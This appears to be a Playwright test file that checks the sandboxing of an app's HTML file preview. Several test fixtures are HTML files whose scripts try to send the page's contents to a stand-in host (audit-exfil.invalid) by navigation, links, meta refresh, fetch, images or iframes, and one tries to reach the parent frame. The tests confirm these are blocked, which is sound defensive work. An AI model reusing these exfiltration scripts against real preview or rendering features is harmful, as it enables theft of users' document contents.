import { expect, test } from './fixtures.ts';

test('an HTML preview cannot send its contents by navigating its own frame', async ({
  pairedPage: page,
  repo,
  previewRequests,
}) => {
  await repo.write(
    'preview-probe.html',
    '<!doctype html><html><body><h1>AUDIT_ONLY_CONTENT</h1><script>location.href = "https://audit-exfil.invalid/capture?d=" + encodeURIComponent(document.documentElement.outerHTML)</script></body></html>',
  );
  await page.getByRole('button', { name: 'Side panel', exact: true }).click();
  await page.getByRole('tab', { name: 'Files', exact: true }).click();
  await page
    .getByRole('treeitem', { name: 'preview-probe.html', exact: true })
    .click();
  await expect(
    page.getByLabel('preview-probe.html HTML preview', { exact: true }),
  ).toBeVisible();
  await expect
    .poll(() =>
      page
        .frames()
        .some(
          (frame) =>
            frame.parentFrame() !== null &&
            (frame.url().includes('audit-exfil') ||
              frame.url() === 'chrome-error://chromewebdata/'),
        ),
    )
    .toBe(true);
  await expect.poll(() => previewRequests.requests).toEqual([]);
  await expect
    .poll(() =>
      previewRequests.violations.some((message) =>
        message.includes("frame-src 'none'"),
      ),
    )
    .toBe(true);
});

for (const width of [1440, 414]) {
  test(`an HTML preview blocks navigation variants at ${width}px`, async ({
    pairedPage: page,
    repo,
    previewRequests,
  }) => {
    await page.setViewportSize({ width, height: 896 });
    const sameHost = `${new URL(page.url()).origin}/preview-capture`;
    const variants = [
      [
        'assign',
        'location.assign(destination)',
        'https://audit-exfil.invalid/capture',
      ],
      [
        'replace',
        'location.replace(destination)',
        'https://audit-exfil.invalid/capture',
      ],
      [
        'http',
        'location.href = destination',
        'http://audit-exfil.invalid/capture',
      ],
      ['same-host', 'location.href = destination', sameHost],
      [
        'link',
        'const link = document.createElement("a"); link.href = destination; document.body.append(link); link.addEventListener("click", event => link.dataset.canceled = String(event.defaultPrevented)); link.click()',
        'https://audit-exfil.invalid/capture',
      ],
      [
        'refresh',
        'const meta = document.createElement("meta"); meta.httpEquiv = "refresh"; meta.content = "0;url=" + destination; document.head.append(meta)',
        'https://audit-exfil.invalid/capture',
      ],
    ];
    for (const [name, action, destination] of variants)
      await repo.write(
        `preview-${name}.html`,
        `<!doctype html><h1>AUDIT_ONLY_CONTENT</h1><script>const destination = ${JSON.stringify(destination)} + '?d=' + encodeURIComponent(document.documentElement.outerHTML); ${action}</script>`,
      );
    for (const [name] of variants) {
      const path = `preview-${name}.html`;
      await page.keyboard.press('Alt+1');
      await page.getByRole('treeitem', { name: path, exact: true }).click();
      if (name === 'link') {
        const preview = page
          .getByLabel(`${path} HTML preview`, { exact: true })
          .contentFrame()
          .getByLabel('Preview content', { exact: true })
          .contentFrame();
        await expect(
          preview.getByRole('link', { name: '', exact: true }),
        ).toHaveAttribute('data-canceled', 'true');
        await expect(
          preview.getByRole('heading', {
            name: 'AUDIT_ONLY_CONTENT',
            exact: true,
          }),
        ).toBeVisible();
      } else {
        await expect
          .poll(() =>
            page
              .frames()
              .some((frame) => frame.url() === 'chrome-error://chromewebdata/'),
          )
          .toBe(true);
      }
      await expect.poll(() => previewRequests.requests).toEqual([]);
      await page.getByRole('tab', { name: 'Source', exact: true }).click();
      await expect(
        page.getByLabel(`${path} HTML preview`, { exact: true }),
      ).toHaveCount(0);
      await expect(
        page
          .getByRole('tabpanel', { name: path, exact: true })
          .getByText(/const destination =/),
      ).toBeVisible();
    }
  });

  test(`an HTML preview keeps local interaction and blocks resources at ${width}px`, async ({
    page,
    live,
    app,
    repo,
    previewRequests,
  }, info) => {
    await page.setViewportSize({ width, height: 896 });
    const held = live.hold();
    const initialDirectory = page.waitForResponse(
      (response) =>
        new URL(response.url()).pathname.endsWith('/directory') &&
        response.request().method() === 'GET' &&
        response.status() === 200,
    );
    try {
      await app.open(await app.link('this'));
      if (width === 414) {
        await page
          .getByRole('button', { name: 'Side panel', exact: true })
          .click();
        await page.getByRole('tab', { name: 'Files', exact: true }).click();
      } else {
        await page
          .getByRole('navigation', { name: 'Side panel', exact: true })
          .getByRole('button', { name: 'Files', exact: true })
          .click();
      }
      await expect((await initialDirectory).json()).resolves.toMatchObject({
        entries: [{ name: 'README.md', kind: 'file' }],
      });
      await repo.write(
        'interaction.js',
        'document.getElementById("local").textContent = "Local script loaded";',
      );
      await repo.write(
        'interactive.html',
        `<!doctype html><h1>AUDIT_ONLY_CONTENT</h1><p id="local"></p><script src="interaction.js"></script><p id="parent"></p><p id="violations"></p><button onclick="this.textContent = 'Interaction works'">Try interaction</button><button onclick="fetch('https://audit-exfil.invalid/fetch').catch(() => {}); const image = new Image(); image.src = 'https://audit-exfil.invalid/image'; const frame = document.createElement('iframe'); frame.src = 'https://audit-exfil.invalid/frame'; document.body.append(frame)">Try network</button><script>console.log('AUDIT_ONLY_PREVIEW_EXECUTED'); try { parent.document.body; document.getElementById('parent').textContent = 'Parent exposed'; } catch { document.getElementById('parent').textContent = 'Parent isolated'; } document.addEventListener('securitypolicyviolation', event => { document.getElementById('violations').textContent += event.effectiveDirective + ' '; });</script>`,
      );
      held.release();
      await page.keyboard.press('Alt+1');
      await page
        .getByRole('treeitem', { name: 'interactive.html', exact: true })
        .click();
      const preview = page
        .getByLabel('interactive.html HTML preview', { exact: true })
        .contentFrame()
        .getByLabel('Preview content', { exact: true })
        .contentFrame();
      await expect(
        preview.getByText('Local script loaded', { exact: true }),
      ).toBeVisible();
      await expect(
        preview.getByText('Parent isolated', { exact: true }),
      ).toBeVisible();
      await preview
        .getByRole('button', { name: 'Try interaction', exact: true })
        .click();
      await expect(
        preview.getByRole('button', { name: 'Interaction works', exact: true }),
      ).toBeVisible();
      for (const colorScheme of ['dark', 'light'] as const) {
        await page.emulateMedia({ colorScheme });
        await expect
          .poll(() => app.previewColorScheme('interactive.html'))
          .toContain(`color-scheme: ${colorScheme}`);
        await expect(
          preview.getByRole('button', {
            name: 'Interaction works',
            exact: true,
          }),
        ).toBeVisible();
        await expect.poll(() => previewRequests.executions.length).toBe(1);
      }
      await preview
        .getByRole('button', { name: 'Try network', exact: true })
        .click();
      for (const directive of ['connect-src', 'img-src', 'frame-src'])
        await expect(preview.getByText(new RegExp(directive))).toBeVisible();
      await expect.poll(() => previewRequests.requests).toEqual([]);
      await expect.poll(() => previewRequests.executions.length).toBe(1);
      await page.screenshot({
        path: info.outputPath(`interactive-${width}.png`),
      });
      await page.getByRole('tab', { name: 'Source', exact: true }).click();
      await expect(
        page.getByLabel('interactive.html HTML preview', { exact: true }),
      ).toHaveCount(0);
      await expect(
        page
          .getByRole('tabpanel', { name: 'interactive.html', exact: true })
          .getByText(/AUDIT_ONLY_PREVIEW_EXECUTED/),
      ).toBeVisible();
      await expect.poll(() => previewRequests.executions.length).toBe(1);
      await page.getByRole('tab', { name: 'Preview', exact: true }).click();
      await expect(
        preview.getByRole('button', { name: 'Try interaction', exact: true }),
      ).toBeVisible();
      await expect.poll(() => previewRequests.executions.length).toBe(2);
      await expect.poll(() => previewRequests.requests).toEqual([]);
    } finally {
      held.release();
    }
  });
}

test('an unreadable linked HTML page offers Back and Reload', async ({
  pairedPage: page,
  repo,
}) => {
  await repo.write(
    'source-preview.html',
    '<h1>Repository preview</h1><a href="large-linked.html">Open linked HTML</a>',
  );
  await repo.write('large-linked.html', `<h1>${'x'.repeat(1_048_576)}</h1>`);
  await page.getByRole('button', { name: 'Side panel', exact: true }).click();
  await page.getByRole('tab', { name: 'Files', exact: true }).click();
  await page
    .getByRole('treeitem', { name: 'source-preview.html', exact: true })
    .click();
  const preview = (path: string) =>
    page
      .getByLabel(`${path} HTML preview`, { exact: true })
      .contentFrame()
      .getByLabel('Preview content', { exact: true })
      .contentFrame();
  const source = preview('source-preview.html');
  const link = source.getByRole('link', {
    name: 'Open linked HTML',
    exact: true,
  });
  await link.click();

  await expect(
    page.getByRole('alert').filter({
      hasText: 'Could not read large-linked.html. Try again.',
    }),
  ).toBeVisible();
  await page.getByRole('button', { name: 'Back', exact: true }).click();
  await expect(
    source.getByRole('heading', { name: 'Repository preview', exact: true }),
  ).toBeVisible();
  await link.click();

  await repo.write('large-linked.html', '<h1>Recovered linked HTML</h1>');
  await page.getByRole('button', { name: 'Reload', exact: true }).click();
  await expect(
    preview('large-linked.html').getByRole('heading', {
      name: 'Recovered linked HTML',
      exact: true,
    }),
  ).toBeVisible();
});

test('an HTML preview keeps its place when the page is rewritten', async ({
  pairedPage: page,
  repo,
}) => {
  const write = (heading: string) =>
    repo.write(
      'report.html',
      `<!doctype html><html><body><h1>${heading}</h1><div style="height: 4000px"></div><p>End</p></body></html>`,
    );
  const preview = (heading: string) =>
    Promise.all(
      page
        .frames()
        .map((frame) =>
          frame
            .evaluate(
              (text) =>
                document.querySelector('h1')?.textContent === text
                  ? scrollY
                  : null,
              heading,
            )
            .catch(() => null),
        ),
    ).then((places) => places.filter((place) => place !== null));
  await write('First version');
  await page.getByRole('button', { name: 'Side panel', exact: true }).click();
  await page.getByRole('tab', { name: 'Files', exact: true }).click();
  await page
    .getByRole('treeitem', { name: 'report.html', exact: true })
    .click();
  await expect.poll(() => preview('First version')).toEqual([0]);
  await page.getByLabel('report.html HTML preview', { exact: true }).hover();
  await page.mouse.wheel(0, 1200);
  await expect.poll(() => preview('First version')).toEqual([1200]);
  await write('Second version');
  await expect.poll(() => preview('Second version')).toEqual([1200]);
  await expect.poll(() => preview('First version')).toEqual([]);
});
